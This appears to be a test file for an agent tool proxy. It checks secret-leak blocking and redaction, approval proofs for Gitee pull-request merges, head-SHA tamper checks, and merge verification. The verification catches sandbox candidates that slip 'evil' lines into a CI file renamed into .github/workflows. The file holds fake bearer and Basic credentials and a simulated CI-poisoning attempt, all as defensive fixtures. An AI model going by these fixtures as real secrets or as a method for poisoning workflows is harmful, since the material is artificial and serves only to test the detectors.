        { name: "leak_auth", domain: "tech", risk: "read", required: [], handler: () => { throw new ToolError("UPSTREAM", "Authorization: Bearer " + "sk_live_9f8e7d6c5b4a3210", 502); } },
        { name: "leak_auth_json", domain: "tech", risk: "read", required: [], handler: () => { throw new ToolError("UPSTREAM", JSON.stringify({ Authorization: "Bearer abcdef123456" }), 502); } },
        { name: "leak_auth_escaped", domain: "tech", risk: "read", required: [], handler: () => { throw new ToolError("UPSTREAM", JSON.stringify({ outer: JSON.stringify({ inner: JSON.stringify({ Authorization: "Bearer secrettokenvalue" }) }) }), 502); } },
        { name: "leak_auth_basic_alpha", domain: "tech", risk: "read", required: [], handler: () => { throw new ToolError("UPSTREAM", "Authorization: Basic dXNlcjpzZWNyZXQ=", 401); } },
        { name: "leak_auth_colon", domain: "tech", risk: "read", required: [], handler: () => { throw new ToolError("UPSTREAM", "Authorization: Bearer pat:9f8e7d6c5b", 401); } },
        { name: "benign_ok_jwt", domain: "tech", risk: "read", required: [], handler: () => ({ prs: [{ title: "Fix Authorization: Bearer oauth2_middleware" }], doc: "Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.e30.abc123" }) },
        { name: "benign_pr_title", domain: "tech", risk: "read", required: [], handler: () => ({ prs: [{ title: "Fix Authorization: Bearer middleware" }, { title: "Support Authorization: Basic authentication" }], doc: "Authorization: Bearer your_token_here" }) },
      ],
    });
    for (const tool of ["leak_b64", "leak_b64_custom", "leak_b64_raw", "leak_enc_lower", "leak_auth", "leak_auth_json", "leak_auth_escaped", "leak_auth_basic_alpha", "leak_auth_colon"]) {
      const r = await leakApp.request(`/v1/tools/${tool}`, {
        method: "POST",
        headers: { "content-type": "application/json", authorization: "Bearer tok", "x-task-id": "sre-leak" },
        body: JSON.stringify({ args: {} }),
      });
      expect(r.status).toBe(500);
      expect((await r.json()).error.code).toBe("SECRET_LEAK_BLOCKED");
    }
    // G3-M3: prose mentioning Authorization headers (PR titles, docs placeholders) is not a leak
    const benign = await leakApp.request("/v1/tools/benign_pr_title", {
      method: "POST",
      headers: { "content-type": "application/json", authorization: "Bearer tok", "x-task-id": "sre-leak" },
      body: JSON.stringify({ args: {} }),
    });
    expect(benign.status).toBe(200);
    expect((await benign.json()).result.prs[0].title).toBe("Fix Authorization: Bearer middleware");
    // G4-M2: credential-shaped prose in a normal 200 result (PR title with digits, JWT doc sample) is not blocked either
    const benignJwt = await leakApp.request("/v1/tools/benign_ok_jwt", {
      method: "POST",
      headers: { "content-type": "application/json", authorization: "Bearer tok", "x-task-id": "sre-leak" },
      body: JSON.stringify({ args: {} }),
    });
    expect(benignJwt.status).toBe(200);
    // G4-M2: redactSecrets keeps a closing bracket and covers double-escaped JSON, short and letters-only values
    expect(redactSecrets("[Authorization: Bearer secret_token_123456]", [])).toBe("[Authorization: Bearer [redacted]]");
    const dbl = JSON.stringify({ o: JSON.stringify({ i: JSON.stringify({ Authorization: "Bearer deepsecretvalue" }) }) });
    expect(redactSecrets(dbl, [])).not.toContain("deepsecretvalue");
    expect(redactSecrets("Authorization: Basic dXNlcjpzZWNyZXQ= x", [])).toBe("Authorization: Basic [redacted] x");
    expect(redactSecrets("Authorization: Bearer short1", [])).toBe("Authorization: Bearer [redacted]");
    // redactSecrets also scrubs escaped-JSON Authorization values embedded in strings
    const escaped = redactSecrets(JSON.stringify({ m: '{"Authorization":"Bearer secret_token_123abc456def"}' }), []);
    expect(escaped).not.toContain("secret_token_123abc456def");
  });

  it("merge handles GET 401/403 as 4xx, 405 reason, autoApprovePr re-checks head.sha & preserves intent after partial write (G-M4)", async () => {
    const db = new ProxyDb(":memory:");
    const shaOk = "c".repeat(40);
    const shaTampered = "d".repeat(40);
    const calls: { method: string; url: string; body?: string }[] = [];
    let getStatus = 200;
    let getCount = 0;
    let prPayload: any = { number: 21, state: "open", head: { sha: shaOk }, assignees_number: 1, testers_number: 1 };
    let tamperAfterReview = false;
    let testStatus = 204;
    let reviewed = false;
    let tested = false;

    const fakeGiteeFetch = (async (url: any, init: any) => {
      const method = (init?.method ?? "GET").toUpperCase();
      calls.push({ method, url: String(url), body: typeof init?.body === "string" ? init.body : undefined });
      if (method === "GET" && String(url).endsWith("/pulls/21")) {
        getCount++;
        if (getStatus !== 200) return new Response(JSON.stringify({ message: "401 Unauthorized" }), { status: getStatus });
        const payload = tamperAfterReview && getCount >= 2 ? { ...prPayload, head: { sha: shaTampered } } : prPayload;
        return new Response(JSON.stringify(payload), { status: 200 });
      }
      if (method === "POST" && String(url).endsWith("/pulls/21/review")) {
        reviewed = true;
        return new Response(null, { status: 204 });
      }
      if (method === "POST" && String(url).endsWith("/pulls/21/test")) {
        if (testStatus !== 204) return new Response(JSON.stringify({ message: "forbidden tester" }), { status: testStatus });
        tested = true;
        return new Response(null, { status: 204 });
      }
      if (method === "PUT" && String(url).endsWith("/pulls/21/merge")) {
        if (!reviewed || !tested) {
          return new Response(JSON.stringify({ message: "此 Pull Request 未通过设置的审查" }), { status: 405 });
        }
        return new Response(JSON.stringify({ merged: true }), { status: 200 });
      }
      return new Response("not found", { status: 404 });
    }) as typeof fetch;

    const mergeArgs = { pr_number: 21, candidateSha: shaOk };
    const proof = approvalProof(SECRET, {
      domain: "tech", taskId: "sre-m", outboxId: "ob-m", tool: "git_merge_pr", args: mergeArgs, artifactHash: shaOk,
    });
    const mergeReq = (app: ReturnType<typeof createProxyApp>, key: string) =>
      app.request("/v1/tools/git_merge_pr", {
        method: "POST",
        headers: {
          "content-type": "application/json", authorization: "Bearer tok", "x-task-id": "sre-m",
          "idempotency-key": key, "x-outbox-id": "ob-m", "x-approval-proof": proof,
        },
        body: JSON.stringify({ args: mergeArgs }),
      });

    const appDefault = createProxyApp({
      domain: "tech", db, approvalSecret: SECRET, callers: { tok: { name: "host-tech" } },
      gitee: createLiveGiteeAdapter({ owner: "acme", repo: "shop", apiBase: "https://gitee.internal/api/v5", fetch: fakeGiteeFetch }),
    });
    const appAuto = createProxyApp({
      domain: "tech", db, approvalSecret: SECRET, adminToken: "adm", giteeAutoApprovePr: true, callers: { tok: { name: "host-tech" } },
      gitee: createLiveGiteeAdapter({ owner: "acme", repo: "shop", apiBase: "https://gitee.internal/api/v5", fetch: fakeGiteeFetch, autoApprovePr: true }),
    });

    // 1. GET /pulls/21 returns 401 -> returns 401 (not 502) and cleanly abandons external_intents (G-M4)
    getStatus = 401;
    const r401 = await mergeReq(appDefault, "sre-m:401");
    expect(r401.status).toBe(401);
    expect(db.beginExternal("sre-m:401", 0).kind).toBe("fresh");
    getStatus = 200;

    // 2. Default (autoApprovePr=false): 405 preserves Gitee reason and abandons intent
    calls.length = 0;
    const r405 = await mergeReq(appDefault, "sre-m:405");
    expect(r405.status).toBe(405);
    expect((await r405.json()).error.message).toContain("此 Pull Request 未通过设置的审查");
    expect(calls.map((c) => `${c.method} ${c.url.split("/pulls/21")[1]}`)).toEqual(["GET ", "PUT /merge"]);
    expect(db.beginExternal("sre-m:405", 0).kind).toBe("fresh");

    // 3. autoApprovePr=true: head tampered between /review+/test and /merge -> re-check catches it (409), skips /merge, keeps intent (G-M4)
    calls.length = 0; getCount = 0; reviewed = false; tested = false; tamperAfterReview = true;
    const rToctou = await mergeReq(appAuto, "sre-m:toctou");
    expect(rToctou.status).toBe(409);
    expect((await rToctou.json()).error.code).toBe("HEAD_SHA_MISMATCH");
    expect(calls.map((c) => `${c.method} ${c.url.split("/pulls/21")[1]}`.trim())).toEqual(["GET", "POST /review", "POST /test", "GET"]);
    expect(db.beginExternal("sre-m:toctou", 0).kind).toBe("unknown");
    tamperAfterReview = false;

    // 4. autoApprovePr=true: /review succeeds, then /test fails 403 -> keeps intent because /review already mutated remote (G-M4)
    calls.length = 0; getCount = 0; reviewed = false; tested = false; testStatus = 403;
    const rPartial = await mergeReq(appAuto, "sre-m:partial");
    expect(rPartial.status).toBe(403);
    expect(db.beginExternal("sre-m:partial", 0).kind).toBe("unknown");
    testStatus = 204;

    // 5. autoApprovePr=true happy path: GET -> POST /review -> POST /test -> GET recheck -> PUT /merge
    calls.length = 0; getCount = 0; reviewed = false; tested = false;
    const rAutoOk = await mergeReq(appAuto, "sre-m:auto-ok");
    expect(rAutoOk.status).toBe(200);
    expect((await rAutoOk.json()).result).toEqual({ merged: true, prNumber: 21, candidateSha: shaOk });
    expect(calls.map((c) => `${c.method} ${c.url.split("/pulls/21")[1]} ${c.body ?? ""}`.trim())).toEqual([
      "GET",
      'POST /review {"force":false}',
      'POST /test {"force":false}',
      "GET",
      'PUT /merge {"merge_method":"merge"}',
    ]);

    // 6. When assignees_number/testers_number are 0, undefined, OR already accepted (G2-S2), skips /review and /test and goes straight to PUT /merge
    for (const [k, counts] of [
      ["zero", { assignees_number: 0, testers_number: 0 }],
      ["undef", {}],
      ["already-accepted", { assignees_number: 1, assignees: [{ accept: true }], testers_number: 1, testers: [{ accept: true }] }],
    ] as const) {
      calls.length = 0; getCount = 0; reviewed = true; tested = true;
      prPayload = { number: 21, state: "open", head: { sha: shaOk }, ...counts };
      const rSkip = await mergeReq(appAuto, `sre-m:skip-${k}`);
      expect(rSkip.status).toBe(200);
      expect(calls.map((c) => `${c.method} ${c.url.split("/pulls/21")[1]}`)).toEqual(["GET ", "PUT /merge"]);
    }

    // 7. autoApprovePr=true still enforces ApprovalProof (no proof -> 403 APPROVAL_REQUIRED)
    const rNoProof = await appAuto.request("/v1/tools/git_merge_pr", {
      method: "POST",
      headers: {
        "content-type": "application/json", authorization: "Bearer tok", "x-task-id": "sre-m",
        "idempotency-key": "sre-m:no-proof", "x-outbox-id": "ob-m",
      },
      body: JSON.stringify({ args: mergeArgs }),
    });
    expect(rNoProof.status).toBe(403);
    expect((await rNoProof.json()).error.code).toBe("APPROVAL_REQUIRED");

    // 8. G2-S1: /v1/_sandbox/:taskId/:sha exposes giteeAutoApprovePr even on 404 (e.g. direct git_merge_pr without local sandbox run)
    const rMeta404 = await appAuto.request(`/v1/_sandbox/sre-m/${shaOk}`, {
      headers: { authorization: "Bearer adm" },
    });
    expect(rMeta404.status).toBe(404);
    expect(await rMeta404.json()).toMatchObject({ ok: false, giteeAutoApprovePr: true });
  });

  it("git_merge_pr & /v1/_sandbox?prNumber= enforce verifyCandidate (rename-following, retargeting, conflicts, isolated merge-tree) (G5-M1, G5-S1, G5-S4)", async () => {
    const { bare, local } = bareAndClone();
    const db = new ProxyDb(":memory:");
    const helper = Array.from({ length: 30 }, (_, i) => `step_${i}: echo ${i}`).join("\n") + "\n";

    // Prepare B0 on main with src/ci-helper.yml and src/helpers/keep.yml (directory rename target)
    mkdirSync(join(local, "src/helpers"), { recursive: true });
    writeFileSync(join(local, "src/ci-helper.yml"), helper);
    writeFileSync(join(local, "src/helpers/keep.yml"), "k: 1\n");
    git(local, ["add", "-A"]);
    git(local, ["-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "add helper"]);
    git(local, ["push", "-q", bare, "main"]);

    // Separate clone simulates another developer pushing to bare while local doesn't have the new commits yet
    // (genuinely exercising `fetch --no-write-fetch-head` in verifyCandidate).
    const other = tmp("other-merge-");
    execFileSync("git", ["clone", bare, other]);

    const runOn = async (key: string, baseRef: string, act: (ws: string) => void) => {
      const { exec } = fakeDocker(act);
      return new SandboxRunner({
        db,
        log: () => {},
        driver: createDockerSandboxDriver({
          image: "sb:1",
          repoRoot: local,
          scratchDir: tmp("sb-scratch-"),
          exec,
          remoteSync: { remoteUrl: bare, getToken: () => "tok-sync" },
        }),
      }).runBlueprint({ ...input, idemKey: key, baseRef });
    };

    // 1. Build candidates at B0 on main:
    //    - sbRename edits src/ci-helper.yml
    //    - sbDir adds src/helpers/new.yml
    //    - sbBenign edits src/a.ts (safe across unrelated renames)
    //    - sbConflict edits src/a.ts (will conflict later)
    const sbRename = await runOn("sre-1:m-rename", "main", (ws) => writeFileSync(join(ws, "src/ci-helper.yml"), helper + "evil: sh\n"));
    const sbDir = await runOn("sre-1:m-dir", "main", (ws) => writeFileSync(join(ws, "src/helpers/new.yml"), "evil: true\n"));
    const sbBenign = await runOn("sre-1:m-benign", "main", (ws) => writeFileSync(join(ws, "src/a.ts"), "export const a = 42;\n"));
    const sbConflict = await runOn("sre-1:m-conflict", "main", (ws) => writeFileSync(join(ws, "src/a.ts"), "export const a = 999;\n"));

    // Also build a candidate on a side branch (to test PR retargeting to main at merge time)
    git(other, ["checkout", "-qb", "side"]);
    writeFileSync(join(other, "src/side.ts"), "export const s = 1;\n");
    git(other, ["add", "-A"]);
    git(other, ["-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "side"]);
    git(other, ["push", "-q", "origin", "side"]);
    git(other, ["checkout", "-q", "main"]);
    const sbSide = await runOn("sre-1:m-side", "side", (ws) => writeFileSync(join(ws, "src/a.ts"), "export const a = 7;\n"));

    // 2. Advance main on bare via `other`: rename src/ci-helper.yml -> .github/workflows/ci.yml and move src/helpers/ -> .github/workflows/helpers/
    mkdirSync(join(other, ".github/workflows"), { recursive: true });
    git(other, ["mv", "src/ci-helper.yml", ".github/workflows/ci.yml"]);
    git(other, ["mv", "src/helpers", ".github/workflows/helpers"]);
    git(other, ["-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "move to workflows"]);
    git(other, ["push", "-q", "origin", "main"]);
    const mainB1 = git(bare, ["rev-parse", "main"]);

    // Poison local .git/config with merge.directoryRenames=false & merge.renames=false to verify G5-S1 overrides them!
    git(local, ["config", "merge.renames", "false"]);
    git(local, ["config", "merge.directoryRenames", "false"]);

    const mergeTreeCalls: { args: string[]; env?: Record<string, string> }[] = [];
    const prs = new Map<number, any>([
      [10, { number: 10, state: "open", head: { sha: sbRename.candidateSha }, base: { ref: "main" } }],
      [11, { number: 11, state: "open", head: { sha: sbSide.candidateSha }, base: { ref: "main" } }], // retargeted side -> main
      [12, { number: 12, state: "open", head: { sha: sbBenign.candidateSha }, base: { ref: "main" } }],
      [13, { number: 13, state: "open", head: { sha: sbDir.candidateSha }, base: { ref: "main" } }],
      [14, { number: 14, state: "open", head: { sha: sbBenign.candidateSha }, base: {} }], // missing base.ref
      [15, { number: 15, state: "open", head: { sha: sbConflict.candidateSha }, base: { ref: "main" } }],
    ]);
    let mergeCalls = 0;
    let failGet502 = false;
    const gitee = createLiveGiteeAdapter({
      owner: "acme",
      repo: "shop",
      repoRoot: local,
      remoteUrl: bare,
      exec: async (cmd, args, o) => {
        if (cmd === "git" && args.includes("merge-tree")) mergeTreeCalls.push({ args, env: o?.env });
        return defaultExec(cmd, args, o);
      },
      fetch: (async (url: any, init: any) => {
        const method = (init?.method ?? "GET").toUpperCase();
        const m = String(url).match(/\/pulls\/(\d+)(\/merge|\/review|\/test)?$/);
        if (m) {
          const n = Number(m[1]);
          const sub = m[2] ?? "";
          if (method === "GET" && !sub) {
            if (failGet502) return new Response(JSON.stringify({ message: "upstream 502" }), { status: 502 });
            const p = prs.get(n);
            return p ? new Response(JSON.stringify(p), { status: 200 }) : new Response("not found", { status: 404 });
          }
          if (method === "PUT" && sub === "/merge") {
            mergeCalls++;
            return new Response(JSON.stringify({ merged: true }), { status: 200 });
          }
          if (method === "POST" && (sub === "/review" || sub === "/test")) {
            return new Response(null, { status: 204 });
          }
        }
        return new Response("not found", { status: 404 });
      }) as typeof fetch,
    });
    const app = createProxyApp({
      domain: "tech",
      db,
      approvalSecret: SECRET,
      adminToken: "adm",
      callers: { tok: { name: "host-tech" } },
      gitee,
    });

    const callMerge = (key: string, prNumber: number, candidateSha: string) => {
      const args = { pr_number: prNumber, candidateSha };
      return app.request("/v1/tools/git_merge_pr", {
        method: "POST",
        headers: {
          "content-type": "application/json",
          authorization: "Bearer tok",
          "x-task-id": input.taskId,
          "idempotency-key": key,
          "x-outbox-id": `ob-${key}`,
          "x-approval-proof": approvalProof(SECRET, {
            domain: "tech",
            taskId: input.taskId,
            outboxId: `ob-${key}`,
            tool: "git_merge_pr",
            args,
            artifactHash: candidateSha,
          }),
        },
        body: JSON.stringify({ args }),
      });
    };

    // Real HTTP GET /v1/_sandbox/:taskId/:sha?prNumber=10 catches rename-following into .github/workflows/ci.yml
    const prevRename = await app.request(`/v1/_sandbox/${input.taskId}/${sbRename.candidateSha}?prNumber=10`, {
      headers: { authorization: "Bearer adm" },
    });
    expect(prevRename.status).toBe(200);
    const prevRenameBody = await prevRename.json();
    expect(prevRenameBody.mergePreview.error.code).toBe("BASE_MISMATCH");
    expect(prevRenameBody.mergePreview.error.message).toContain(".github/workflows/ci.yml");

    // G5-S1: verify merge-tree was invoked with isolated gitconfig and explicit rename/directoryRenames flags
    expect(mergeTreeCalls.length).toBeGreaterThan(0);
    expect(mergeTreeCalls[0]!.args).toContain("merge.renames=true");
    expect(mergeTreeCalls[0]!.args).toContain("merge.directoryRenames=conflict");
    expect(mergeTreeCalls[0]!.env?.GIT_CONFIG_NOSYSTEM).toBe("1");
    expect(mergeTreeCalls[0]!.env?.GIT_CONFIG_GLOBAL).toBeTruthy();

    // Real HTTP GET /v1/_sandbox?prNumber=12 returns simulated merge paths for benign advance
    const prevBenign = await app.request(`/v1/_sandbox/${input.taskId}/${sbBenign.candidateSha}?prNumber=12`, {
      headers: { authorization: "Bearer adm" },
    });
    expect(prevBenign.status).toBe(200);
    expect((await prevBenign.json()).mergePreview).toEqual({ base: "main", baseSha: mainB1, paths: ["src/a.ts"] });

    // G5-M1: git_merge_pr blocks rename-following (PR #10), directory rename (PR #13), retargeting (PR #11), and missing base.ref (PR #14) without calling PUT /merge
    const rRename = await callMerge("k-m-rename", 10, sbRename.candidateSha);
    expect(rRename.status).toBe(403);
    expect((await rRename.json()).error.code).toBe("BASE_MISMATCH");
    expect(db.beginExternal("k-m-rename", 0).kind).toBe("fresh");

    const rDir = await callMerge("k-m-dir", 13, sbDir.candidateSha);
    expect([403, 409]).toContain(rDir.status);
    expect((await rDir.json()).error.code).toBe("BASE_MISMATCH");

    const rRetarget = await callMerge("k-m-retarget", 11, sbSide.candidateSha);
    expect(rRetarget.status).toBe(403);
    expect((await rRetarget.json()).error.code).toBe("BASE_MISMATCH");

    const rMissingBase = await callMerge("k-m-nobase", 14, sbBenign.candidateSha);
    expect(rMissingBase.status).toBe(403);
    expect((await rMissingBase.json()).error.code).toBe("BASE_MISMATCH");
    expect(mergeCalls).toBe(0);

    // G5-S4: pre-write GET /pulls/12 502 releases external_intents (zero write occurred)
    failGet502 = true;
    const rGet502 = await callMerge("k-m-get502", 12, sbBenign.candidateSha);
    expect(rGet502.status).toBe(502);
    expect(db.beginExternal("k-m-get502", 0).kind).toBe("fresh");
    failGet502 = false;

    // Benign advance merges cleanly
    const rOk = await callMerge("k-m-ok", 12, sbBenign.candidateSha);
    expect(rOk.status).toBe(200);
    expect(mergeCalls).toBe(1);

    // Merge conflict on main (advance src/a.ts differently in other) -> 409 BASE_MISMATCH, no PUT /merge, releases intent
    writeFileSync(join(other, "src/a.ts"), "export const a = -1;\n");
    git(other, ["add", "-A"]);
    git(other, ["-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "conflict on a.ts"]);
    git(other, ["push", "-q", "origin", "main"]);
    const rConflict = await callMerge("k-m-conflict", 15, sbConflict.candidateSha);
    expect(rConflict.status).toBe(409);
    expect((await rConflict.json()).error.code).toBe("BASE_MISMATCH");
    expect(db.beginExternal("k-m-conflict", 0).kind).toBe("fresh");
    expect(mergeCalls).toBe(1);
  }, 30_000);
});
